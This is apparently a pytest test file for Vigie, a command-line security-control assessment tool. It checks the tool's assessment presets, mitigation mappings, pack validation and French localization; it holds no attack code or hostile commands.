    assert got["lang"] == lang and got["langs"] == (
        ["en", "fr"] if lang == "fr" else ["en", "fr", "xx"]
    )
    assert got["undo"] == "[Undo]"
    # What the pack leaves out: Vigie's French, or English for a language Vigie lacks.
    assert got["files"] == ("Fichiers à télécharger" if lang == "fr" else "Files to download")
    assert got["one"] == one  # French counts 0 as singular
    assert got["many"] == "[many 2]"
    # As in Python: the library maps ten controls, the words of the two others map nothing.
    assert got["added"] == 12 and got["mapped"] == 0
    assert (got["first"]["source"], got["first"]["validated_by"]) == ("library", "Security team")
    assert got["int09"] == ["M1053"]


# --------------------------------------------------------------------------- the commands


def run(*args: str) -> int:
    return cli.main(list(args))


def test_assess_with_a_preset_and_the_pack_questionnaire(tmp_path, capsys):
    code = run(
        "assess",
        "--pack",
        str(EXAMPLE),
        "--preset",
        "ai-attacks",
        "-o",
        str(tmp_path / "out"),
        "--no-open",
        "--format",
        "html,json",
        "--plain",
    )
    assert code == 0
    result = json.loads((tmp_path / "out" / "assessment.json").read_text(encoding="utf-8"))
    assert result["rule"] == "weakest" and result["ai_offense"] is True
    assert result["title"] == "Short interview (example)"
    mapped = (tmp_path / "out" / "questionnaire-mapped.csv").read_text(encoding="utf-8")
    assert "validated by Security team on 2026-11-02" in mapped
    assert "10 control(s) took a validated mapping" in capsys.readouterr().out


def test_options_given_win_over_the_preset(tmp_path):
    code = run(
        "assess",
        "--pack",
        str(EXAMPLE),
        "--preset",
        "ransomware-review",
        "--rule",
        "strongest",
        "--group",
        "APT29",
        "-o",
        str(tmp_path / "out"),
        "--no-open",
        "--format",
        "json",
    )
    assert code == 0
    result = json.loads((tmp_path / "out" / "assessment.json").read_text(encoding="utf-8"))
    assert result["rule"] == "strongest"
    assert "APT29" in json.dumps(result["profile"])


def test_mappings_without_a_pack(tmp_path):
    answers = tmp_path / "answers.csv"
    answers.write_text("id,control,maturity\nA,Multi-factor authentication for remote access,4\n")
    code = run(
        "assess",
        str(answers),
        "--map",
        "--mappings",
        str(EXAMPLE / "mappings" / "library.csv"),
        "-o",
        str(tmp_path / "out"),
        "--no-open",
        "--format",
        "json",
    )
    assert code == 0
    mapped = (tmp_path / "out" / "questionnaire-mapped.csv").read_text(encoding="utf-8")
    assert "M1032" in mapped and "validated" in mapped


@pytest.mark.parametrize(
    ("args", "message"),
    [
        (["--preset", "x"], "--preset needs a pack"),
        (["--pack", str(EXAMPLE), "--preset", "nope"], "has no preset 'nope'"),
        (["--pack", str(EXAMPLE), "--questionnaire", "nope"], "has no questionnaire 'nope'"),
        (["--pack", "/no/such/pack"], "no such pack"),
    ],
)
def test_pack_options_explain_mistakes(tmp_path, capsys, args, message):
    assert run("assess", *args, "-o", str(tmp_path / "o"), "--no-open") == 2
    assert message in capsys.readouterr().err


def test_web_build_and_pack_commands(tmp_path, capsys, pack_dir):
    assert run("web", "build", "--pack", str(EXAMPLE), "-o", str(tmp_path / "site")) == 0
    assert (tmp_path / "site" / "index.html").is_file()
    assert run("pack", "check", str(EXAMPLE)) == 0
    out = capsys.readouterr().out
    assert "mapping library: 12 link(s)" in out and "presets: ransomware-review, ai-attacks" in out
    assert "pages: light, dark, font, logo" in out
    assert run("pack", "check", str(tmp_path)) == 1
    assert run("pack", "messages", str(tmp_path / "messages.json")) == 0
    messages = json.loads((tmp_path / "messages.json").read_text(encoding="utf-8"))
    assert messages["assess.rule.weakest"] == "" and "_english" in messages
    # A language Vigie lacks: --strict fails until every text is given.
    (pack_dir / "locales").mkdir(exist_ok=True)
    (pack_dir / "locales" / "xx.json").write_text('{"assess.undo": "[Undo]"}', encoding="utf-8")
    write_manifest(pack_dir, {**manifest(pack_dir), "locales": {"xx": "locales/xx.json"}})
    capsys.readouterr()
    assert run("pack", "check", str(pack_dir)) == 0
    assert run("pack", "check", "--strict", str(pack_dir)) == 1
    assert "xx: " in capsys.readouterr().out
    # French: Vigie gives every text, so a pack that rewords a few passes --strict once it
    # gives its own texts in French too.
    french = json.loads((EXAMPLE / "locales" / "fr.json").read_text(encoding="utf-8"))
    (pack_dir / "locales" / "fr.json").write_text('{"assess.undo": "Revenir"}', encoding="utf-8")
    write_manifest(pack_dir, {**manifest(pack_dir), "locales": {"fr": "locales/fr.json"}})
    capsys.readouterr()
    assert run("pack", "check", "--strict", str(pack_dir)) == 1
    assert "fr: 11 text(s) left untranslated, e.g. pack.description" in capsys.readouterr().out
    (pack_dir / "locales" / "fr.json").write_text(
        json.dumps({**french, "assess.undo": "Revenir"}), encoding="utf-8"
    )
    assert run("pack", "check", "--strict", str(pack_dir)) == 0
    assert run("pack", "check", "--strict", str(EXAMPLE)) == 0
    # pack messages --pack: the pack's own texts too, with the locale's kept.
    out = tmp_path / "fr-messages.json"
    from_ = str(EXAMPLE / "locales" / "fr.json")
    assert run("pack", "messages", str(out), "--pack", str(EXAMPLE), "--from", from_) == 0
    messages = json.loads(out.read_text(encoding="utf-8"))
    assert messages["pack.name"] == "Pack d'exemple"
    assert messages["_english"]["pack.name"] == "Example pack"
